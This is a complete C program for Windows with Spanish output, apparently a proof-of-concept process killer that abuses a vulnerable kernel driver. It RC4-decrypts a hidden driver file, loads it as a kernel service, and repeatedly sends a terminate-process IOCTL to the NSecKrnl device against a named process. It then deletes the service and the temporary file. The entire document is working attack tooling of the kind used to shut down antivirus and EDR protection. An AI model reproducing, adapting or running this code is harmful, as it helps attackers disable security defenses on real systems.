#include <windows.h>
#include <tlhelp32.h>

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>

#define CountOf( Array ) ( sizeof( Array ) / sizeof( ( Array )[0] ) )
#define NsecIoctlTerminateProcess 0x2248E0UL

static const WCHAR   DeviceName[]    = L"\\\\.\\NSecKrnl";
static const WCHAR   EncryptedName[] = L"driver_cifrado.sys";
static volatile LONG StopRequested   = FALSE;

struct TerminateProcessInfo
{
    HANDLE ProcessId;
};

static BOOL WINAPI ConsoleSignal( DWORD Signal )
{
    if ( Signal != CTRL_C_EVENT && Signal != CTRL_BREAK_EVENT )
    {
        return FALSE;
    }

    InterlockedExchange( &StopRequested, TRUE );
    return TRUE;
}

static void Rc4Crypt( BYTE* Data, DWORD DataSize, const BYTE* Key, DWORD KeySize )
{
    BYTE  State[256];
    BYTE  Swap;
    DWORD First  = 0;
    DWORD Second = 0;
    DWORD Index;
    DWORD Stream;

    for ( Index = 0; Index < CountOf( State ); Index++ )
    {
        State[Index] = ( BYTE ) Index;
    }

    for ( Index = 0; Index < CountOf( State ); Index++ )
    {
        Second        = ( Second + State[Index] + Key[Index % KeySize] ) & 0xFF;
        Swap          = State[Index];
        State[Index]  = State[Second];
        State[Second] = Swap;
    }

    Second = 0;
    for ( Index = 0; Index < DataSize; Index++ )
    {
        First         = ( First + 1 ) & 0xFF;
        Second        = ( Second + State[First] ) & 0xFF;
        Swap          = State[First];
        State[First]  = State[Second];
        State[Second] = Swap;
        Stream        = ( State[First] + State[Second] ) & 0xFF;
        Data[Index]  ^= State[Stream];
    }

    SecureZeroMemory( State, sizeof( State ) );
}

static DWORD FindPidByName( LPCWSTR ProcessName )
{
    PROCESSENTRY32W Process = { 0 };
    HANDLE          Snapshot;
    DWORD           ProcessId = 0;

    Snapshot = CreateToolhelp32Snapshot( TH32CS_SNAPPROCESS, 0 );
    if ( Snapshot == INVALID_HANDLE_VALUE )
    {
        printf( "[-] CreateToolhelp32Snapshot fallo (%lu).\n", GetLastError() );
        return 0;
    }

    Process.dwSize = sizeof( Process );
    Process32FirstW( Snapshot, &Process );

    do
    {
        if ( lstrcmpiW( Process.szExeFile, ProcessName ) == 0 )
        {
            ProcessId = Process.th32ProcessID;
            break;
        }
    }
    while ( Process32NextW( Snapshot, &Process ) != FALSE );

    CloseHandle( Snapshot );
    return ProcessId;
}

static void DriverCleanup( SC_HANDLE ScManager, SC_HANDLE Service, LPCWSTR TempPath )
{
    SERVICE_STATUS_PROCESS Status = { 0 };
    SERVICE_STATUS         Stop   = { 0 };
    DWORD                  Needed;
    DWORD                  Attempt;

    if ( Service != NULL )
    {
        ControlService( Service, SERVICE_CONTROL_STOP, &Stop );
        for ( Attempt = 0; Attempt < 50; Attempt++ )
        {
            QueryServiceStatusEx( Service, SC_STATUS_PROCESS_INFO,
                                  ( BYTE* ) &Status, sizeof( Status ), &Needed );

            if ( Status.dwCurrentState == SERVICE_STOPPED )
            {
                break;
            }
            Sleep( 100 );
        }

        DeleteService( Service );
        CloseServiceHandle( Service );
    }

    if ( ScManager != NULL )
    {
        CloseServiceHandle( ScManager );
    }

    DeleteFileW( TempPath );
}

static BOOL DriverLoad( LPCWSTR DriverName, LPCWSTR SourcePath, LPCWSTR TempPath,
                        const BYTE* Key, DWORD KeySize, SC_HANDLE* ScManagerOut,
                        SC_HANDLE* ServiceOut )
{
    LARGE_INTEGER SourceSize = { 0 };
    HANDLE        Source     = INVALID_HANDLE_VALUE;
    HANDLE        Temp       = INVALID_HANDLE_VALUE;
    SC_HANDLE     ScManager  = NULL;
    SC_HANDLE     Service    = NULL;
    BYTE*         Buffer     = NULL;
    DWORD         Size;
    DWORD         Done;

    Source = CreateFileW( SourcePath, GENERIC_READ, FILE_SHARE_READ, NULL,
                          OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL );
    GetFileSizeEx( Source, &SourceSize );
    Size   = ( DWORD ) SourceSize.QuadPart;
    Buffer = ( BYTE* ) malloc( Size );
    if ( Buffer == NULL ||
         ReadFile( Source, Buffer, Size, &Done, NULL ) == FALSE || Done != Size )
    {
        printf( "[-] No se pudo leer el driver cifrado.\n" );
        goto JBClean;
    }
    CloseHandle( Source );
    Source = INVALID_HANDLE_VALUE;

    Rc4Crypt( Buffer, Size, Key, KeySize );
    Temp = CreateFileW( TempPath, GENERIC_WRITE, 0, NULL,
                        CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL );
    if ( Temp == INVALID_HANDLE_VALUE ||
         WriteFile( Temp, Buffer, Size, &Done, NULL ) == FALSE || Done != Size )
    {
        printf( "[-] No se pudo escribir %ls (%lu).\n", TempPath, GetLastError() );
        goto JBClean;
    }
    CloseHandle( Temp );
    Temp = INVALID_HANDLE_VALUE;

    ScManager = OpenSCManagerW( NULL, NULL, SC_MANAGER_CREATE_SERVICE );
    Service = CreateServiceW( ScManager, DriverName, DriverName,
                              SERVICE_START | SERVICE_STOP | SERVICE_QUERY_STATUS | DELETE,
                              SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
                              SERVICE_ERROR_IGNORE, TempPath, NULL, NULL, NULL, NULL, NULL );
    if ( Service == NULL || StartServiceW( Service, 0, NULL ) == FALSE )
    {
        printf( "[-] No se pudo iniciar el driver (%lu).\n", GetLastError() );
        goto JBClean;
    }

    *ScManagerOut = ScManager;
    *ServiceOut   = Service;
    free( Buffer );
    return TRUE;

JBClean:
    if ( Source != INVALID_HANDLE_VALUE )
    {
        CloseHandle( Source );
    }
    if ( Temp != INVALID_HANDLE_VALUE )
    {
        CloseHandle( Temp );
    }

    DriverCleanup( ScManager, Service, TempPath );
    free( Buffer );
    return FALSE;
}

static void TerminatePid( DWORD ProcessId, LPCWSTR DriverName, LPCWSTR SourcePath,
                          LPCWSTR TempPath, const BYTE* Key, DWORD KeySize )
{
    struct TerminateProcessInfo ProcessInfo = { 0 };
    SC_HANDLE                   ScManager   = NULL;
    SC_HANDLE                   Service     = NULL;
    HANDLE                      Device;
    DWORD                       Done;

    if ( DriverLoad( DriverName, SourcePath, TempPath, Key, KeySize,
                     &ScManager, &Service ) == FALSE )
    {
        return;
    }

    if ( InterlockedCompareExchange( &StopRequested, FALSE, FALSE ) != FALSE )
    {
        goto JBClean;
    }

    Device = CreateFileW( DeviceName, GENERIC_READ | GENERIC_WRITE,
                          FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                          OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL );
    if ( Device == INVALID_HANDLE_VALUE )
    {
        printf( "[-] No se pudo abrir %ls (%lu).\n", DeviceName, GetLastError() );
        goto JBClean;
    }

    ProcessInfo.ProcessId = ( HANDLE ) ( ULONG_PTR ) ProcessId;
    DeviceIoControl( Device, NsecIoctlTerminateProcess,
                     &ProcessInfo, sizeof( ProcessInfo ),
                     &ProcessInfo, sizeof( ProcessInfo ), &Done, NULL );
    CloseHandle( Device );
    printf( "[+] IOCTL enviado al PID %lu.\n", ProcessId );

JBClean:
    DriverCleanup( ScManager, Service, TempPath );
}

int main( int Argc, char* Argv[] )
{
    WCHAR  TargetName[MAX_PATH]       = { 0 };
    WCHAR  SourcePath[MAX_PATH]       = { 0 };
    WCHAR  TempPath[MAX_PATH]         = { 0 };
    WCHAR  ServiceName[64]            = { 0 };
    WCHAR* LastSlash;
    DWORD  CurrentProcessId;
    DWORD  KeySize;
    DWORD  TempSize;
    DWORD  ProcessId;

    if ( Argc != 3 || Argv[1][0] == '\0' || Argv[2][0] == '\0' ||
         MultiByteToWideChar( CP_ACP, MB_ERR_INVALID_CHARS, Argv[1], -1,
                              TargetName, CountOf( TargetName ) ) == 0 )
    {
        printf( "Uso: %s <NombreProceso.exe> <ClaveRC4>\n", Argv[0] );
        return EXIT_FAILURE;
    }

    CurrentProcessId = GetCurrentProcessId();
    KeySize          = ( DWORD ) strlen( Argv[2] );
    GetModuleFileNameW( NULL, SourcePath, CountOf( SourcePath ) );
    LastSlash = wcsrchr( SourcePath, L'\\' );
    memcpy( LastSlash + 1, EncryptedName, sizeof( EncryptedName ) );

    TempSize = GetTempPathW( CountOf( TempPath ), TempPath );
    swprintf( ServiceName, CountOf( ServiceName ), L"NSecKrnlPoc-%lu",
              ( unsigned long ) CurrentProcessId );
    swprintf( TempPath + TempSize, CountOf( TempPath ) - TempSize,
              L"NSecKrnl-%lu.sys", ( unsigned long ) CurrentProcessId );

    SetConsoleCtrlHandler( ConsoleSignal, TRUE );
    printf( "[+] Objetivo: %ls\n", TargetName );
    printf( "[.] Pulsa ESC o Ctrl+C para salir.\n" );

    while ( InterlockedCompareExchange( &StopRequested, FALSE, FALSE ) == FALSE )
    {
        if ( GetAsyncKeyState( VK_ESCAPE ) != 0 )
        {
            InterlockedExchange( &StopRequested, TRUE );
            break;
        }

        ProcessId = FindPidByName( TargetName );
        if ( ProcessId == 0 )
        {
            Sleep( 1000 );
            continue;
        }

        printf( "[+] PID detectado: %lu\n", ProcessId );
        TerminatePid( ProcessId, ServiceName, SourcePath, TempPath,
                      ( const BYTE* ) Argv[2], KeySize );
        Sleep( 1000 );
    }

    SetConsoleCtrlHandler( ConsoleSignal, FALSE );
    printf( "[+] Salida completada.\n" );
    return EXIT_SUCCESS;
}
